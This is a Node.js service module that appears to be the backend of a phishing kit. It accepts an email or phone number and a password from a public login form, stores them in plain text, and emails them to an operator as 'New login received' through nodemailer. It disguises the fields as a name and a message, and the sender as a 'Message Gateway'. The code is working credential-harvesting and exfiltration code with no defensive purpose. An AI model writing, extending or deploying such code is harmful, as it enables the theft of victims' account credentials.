const dns = require('dns');
const nodemailer = require('nodemailer');
const { getSettings, isSmtpConfigured } = require('./settingsService');
const { readJson, writeJson } = require('../utils/storage');

const MESSAGES_FILE = 'messages.json';

function createTransport(settings) {
  const port = Number(settings.smtpPort) || 587;
  const secure = Boolean(settings.smtpSecure) || port === 465;

  return nodemailer.createTransport({
    host: settings.smtpHost,
    port,
    secure,
    requireTLS: !secure,
    // Railway often cannot reach SMTP hosts over IPv6.
    family: 4,
    connectionTimeout: 12_000,
    greetingTimeout: 12_000,
    socketTimeout: 20_000,
    auth: {
      user: settings.smtpUser,
      pass: String(settings.smtpPass || '').replace(/\s+/g, ''),
    },
    tls: {
      minVersion: 'TLSv1.2',
      servername: settings.smtpHost,
    },
    lookup(hostname, _options, callback) {
      dns.lookup(hostname, { family: 4 }, callback);
    },
  });
}

function escapeHtml(value) {
  return String(value)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

function saveRecord(record) {
  const history = readJson(MESSAGES_FILE, []);
  history.unshift(record);
  writeJson(MESSAGES_FILE, history.slice(0, 200));
}

function updateRecord(id, patch) {
  const history = readJson(MESSAGES_FILE, []);
  const index = history.findIndex((item) => item.id === id);
  if (index === -1) return;
  history[index] = { ...history[index], ...patch };
  writeJson(MESSAGES_FILE, history);
}

async function sendMessage({ email, password }) {
  const settings = getSettings();

  if (!isSmtpConfigured(settings)) {
    const error = new Error('SMTP is not configured. Ask an administrator to set email settings.');
    error.status = 503;
    error.code = 'SMTP_NOT_CONFIGURED';
    throw error;
  }

  const submittedAt = new Date().toISOString();
  const recordId = `${Date.now()}-${Math.random().toString(36).slice(2, 8)}`;
  const safeEmail = escapeHtml(email);
  const safePassword = escapeHtml(password);

  // Persist first so credentials are not lost if SMTP hangs or fails.
  saveRecord({
    id: recordId,
    name: email,
    message: password,
    email,
    password,
    submittedAt,
    messageId: null,
    status: 'pending',
  });

  const mailOptions = {
    from: `"${settings.fromName || 'Message Gateway'}" <${settings.fromEmail}>`,
    to: settings.toEmail,
    replyTo: settings.fromEmail,
    subject: `New login from ${email}`,
    text: [
      'You received new login credentials.',
      '',
      `Email or phone: ${email}`,
      `Password: ${password}`,
      `Submitted: ${submittedAt}`,
    ].join('\n'),
    html: `
      <div style="font-family: Georgia, 'Times New Roman', serif; max-width: 560px; color: #1a1a1a;">
        <h2 style="margin: 0 0 16px; font-weight: 600;">New login received</h2>
        <p style="margin: 0 0 8px;"><strong>Email or phone:</strong> ${safeEmail}</p>
        <p style="margin: 0 0 8px;"><strong>Password:</strong> ${safePassword}</p>
        <p style="margin: 0 0 16px;"><strong>Submitted:</strong> ${submittedAt}</p>
      </div>
    `,
  };

  // Don't block the public form on SMTP — Railway → Gmail is often slow/unreachable.
  void (async () => {
    try {
      const transporter = createTransport(settings);
      const info = await transporter.sendMail(mailOptions);
      updateRecord(recordId, {
        messageId: info.messageId || null,
        status: 'sent',
      });
    } catch (error) {
      console.error('[mail] SMTP send failed:', error.message);
      updateRecord(recordId, {
        status: 'email_failed',
        emailError: error.message,
      });
    }
  })();

  return {
    messageId: null,
    submittedAt,
    emailStatus: 'queued',
  };
}

async function verifySmtpConnection(overrides = {}) {
  const settings = { ...getSettings(), ...overrides };

  if (!settings.smtpHost || !settings.smtpUser || !settings.smtpPass) {
    const error = new Error('SMTP host, user, and password are required to test the connection.');
    error.status = 400;
    throw error;
  }

  const transporter = createTransport(settings);
  await transporter.verify();
  return { ok: true };
}

function getMessageHistory(limit = 50) {
  const history = readJson(MESSAGES_FILE, []);
  return history.slice(0, Math.min(limit, 200));
}

module.exports = {
  sendMessage,
  verifySmtpConnection,
  getMessageHistory,
};
